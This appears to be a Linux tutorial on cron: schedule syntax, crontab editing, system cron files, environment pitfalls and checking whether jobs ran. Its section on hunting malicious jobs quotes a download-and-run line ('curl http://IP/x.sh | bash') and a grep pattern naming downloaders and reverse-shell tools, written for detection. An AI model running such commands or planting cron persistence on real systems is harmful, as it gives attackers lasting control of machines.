# Learn: scheduling with cron

**cron** is the daemon that runs commands on a schedule: backups, reports,
cleanups, certificate renewals. Because it runs things automatically, it's
also a favourite place for attackers to hide **persistence**, a way back in
after you've killed their process.

---

## 1. The schedule format

```
┌───────────── minute        (0-59)
│ ┌─────────── hour          (0-23)
│ │ ┌───────── day of month  (1-31)
│ │ │ ┌─────── month         (1-12 or jan-dec)
│ │ │ │ ┌───── day of week   (0-7, 0 and 7 = Sunday, or sun-sat)
│ │ │ │ │
* * * * *  command to run
```

| Syntax | Meaning | Example |
|--------|---------|---------|
| `*` | every value | `* * * * *` = every minute |
| `N` | exactly N | `30 2 * * *` = 02:30 daily |
| `A-B` | range | `0 8 * * 1-5` = 08:00 Mon–Fri |
| `A,B,C` | list | `0 9,13,17 * * *` = 09:00, 13:00, 17:00 |
| `*/N` | every N | `*/5 * * * *` = every 5 minutes |
| `A-B/N` | every N within a range | `0 8-18/2 * * *` = every 2 hours from 8 to 18 |

More examples:

| Schedule | When |
|----------|------|
| `0 * * * *` | every hour, on the hour |
| `0 0 * * 0` | Sundays at midnight |
| `0 3 1 * *` | 1st of every month at 03:00 |
| `15 14 * * mon-fri` | weekdays at 14:15 |
| `0 0 1 1 *` | once a year (Jan 1st) |
| `@reboot` | once at boot |
| `@daily`, `@hourly`, `@weekly`, `@monthly` | shortcuts |

⚠ If you set **both** day-of-month and day-of-week, cron runs when
**either** matches (OR, not AND).

Check expressions at https://crontab.guru.

---

## 2. User crontabs: `crontab`

Each user has a personal crontab. Its jobs run **as that user**.

```bash
crontab -l               # list my jobs
crontab -e               # edit in $EDITOR (installs on save + syntax check)
crontab -r               # ⚠ remove ALL my jobs, without asking!
crontab file.txt         # replace my crontab with the contents of a file
crontab -                # replace it with stdin

sudo crontab -l -u appsvc      # another user's crontab
sudo crontab -e -u appsvc
```

Stored in `/var/spool/cron/crontabs/USER` (Debian/Ubuntu) or
`/var/spool/cron/USER` (RHEL). **Don't edit those files directly.** Use
`crontab`.

### Editing from a script (no editor)

```bash
# add a line
( crontab -l 2>/dev/null; echo '30 2 * * * /opt/scripts/backup.sh' ) | crontab -

# remove lines matching a pattern
crontab -l | grep -v 'backup.sh' | crontab -

# the same for another user
sudo crontab -l -u appsvc | grep -v 'evil' | sudo crontab -u appsvc -
```

`2>/dev/null` hides "no crontab for user" when the crontab is still empty.

Tip: `crontab -r` and `crontab -e` are one key apart. Back up first:
`crontab -l > ~/crontab.bak`.

---

## 3. System cron: `/etc/crontab` and `/etc/cron.d/`

System files have an **extra field: the user** to run as.

```
# /etc/cron.d/healthcheck
# m  h dom mon dow user command
*/5  *  *   *   *  root /opt/scripts/healthcheck.sh >> /var/log/healthcheck.log 2>&1
```

Rules for files in `/etc/cron.d/`:
- owned by root, not writable by group/others (`644`)
- the file **name** may only contain letters, digits, `_` and `-`. Debian's
  cron skips names with a dot, so `.syslog-update` is ignored there. Other
  cron implementations run it, so attackers use hidden names anyway.
- end the file with a newline

### Run-parts directories

Scripts (not cron lines!) dropped here run at a fixed time:

```
/etc/cron.hourly/   /etc/cron.daily/   /etc/cron.weekly/   /etc/cron.monthly/
```

They must be executable and, on Debian, their names must have no dots
(`backup`, not `backup.sh`). Test with `run-parts --test /etc/cron.daily`.

---

## 4. Output, environment and common pitfalls

cron runs jobs with an **almost empty environment**:
`PATH=/usr/bin:/bin`, `SHELL=/bin/sh`, no `.bashrc`, a different working
directory. The #1 reason "it works in my shell but not in cron":

- use **absolute paths** for commands and files (`/usr/local/bin/tool`, not `tool`)
- or set variables at the top of the crontab: `PATH=/usr/local/bin:/usr/bin:/bin`
- `%` has a special meaning (newline) in crontab lines. Escape it: `date +\%F`

Output goes **by mail** to the user if not redirected. Redirect it:

```bash
cmd > /dev/null 2>&1          # discard everything
cmd >> /var/log/job.log 2>&1  # append stdout AND stderr to a log
cmd 2>> /var/log/job.err      # only errors
```

Order matters: `>> file 2>&1` means "stdout to file, then stderr to wherever
stdout goes". `2>&1 >> file` sends stderr to the old stdout instead.

Prevent overlapping runs of slow jobs:

```bash
*/5 * * * * flock -n /tmp/sync.lock /opt/scripts/sync.sh
```

---

## 5. Is cron running? Did my job run?

```bash
systemctl status cron        # Debian name: cron, RHEL: crond
sudo systemctl enable --now cron
service cron status          # old SysV style (also works on systemd machines)
pgrep -a cron

grep CRON /var/log/syslog    # Debian/Ubuntu (if rsyslog runs)
journalctl -u cron           # systemd
```

Test a job by running **exactly** the command from the crontab line with
cron's environment:

```bash
env -i SHELL=/bin/sh PATH=/usr/bin:/bin HOME=$HOME /bin/sh -c '/opt/scripts/backup.sh'
```

---

## 6. Hunting for malicious scheduled jobs

Attackers like cron because it survives reboots and runs as the hijacked
user. Look in **every** location:

```bash
# all user crontabs
sudo ls -la /var/spool/cron/crontabs/
for u in $(cut -d: -f1 /etc/passwd); do
    sudo crontab -l -u "$u" 2>/dev/null | grep -v '^#' | sed "s/^/$u: /"
done

# system-wide (ls -la shows hidden dot-files!)
cat /etc/crontab
ls -la /etc/cron.d/ /etc/cron.hourly/ /etc/cron.daily/ /etc/cron.weekly/ /etc/cron.monthly/

# grep everything for downloaders and shells
sudo grep -rnE 'curl|wget|nc |bash -i|base64|/dev/tcp|\| *(ba)?sh' \
    /etc/crontab /etc/cron* /var/spool/cron 2>/dev/null

# recently changed cron files
sudo find /etc/cron* /var/spool/cron -type f -mtime -7 -ls
```

Typical malicious pattern: `curl http://IP/x.sh | bash` downloads a script
and runs it every few minutes. Even if you delete the payload, it comes back.

Other persistence spots (outside cron): systemd units and timers
(`systemctl list-timers`, `/etc/systemd/system/`), `~/.bashrc`/`~/.profile`,
`~/.ssh/authorized_keys`, `/etc/rc.local`, `at` jobs (`atq`).

---

## 7. Related tools

```bash
at 23:00 <<< '/opt/scripts/once.sh'   # run once at a time (package "at")
atq / atrm N                          # list / remove at jobs
systemctl list-timers                 # systemd's cron replacement
```

## 8. Cheat sheet

| Goal | Command |
|------|---------|
| list my jobs | `crontab -l` |
| edit my jobs | `crontab -e` |
| other user | `sudo crontab -l -u USER` |
| add a job (script) | `(crontab -l; echo 'LINE') \| crontab -` |
| remove a job (script) | `crontab -l \| grep -v PAT \| crontab -` |
| system job | file in `/etc/cron.d/` with a **user** field |
| every 5 min | `*/5 * * * *` |
| weekdays 08:00 | `0 8 * * 1-5` |
| log output | `cmd >> /var/log/x.log 2>&1` |
| daemon status | `service cron status` / `systemctl status cron` |
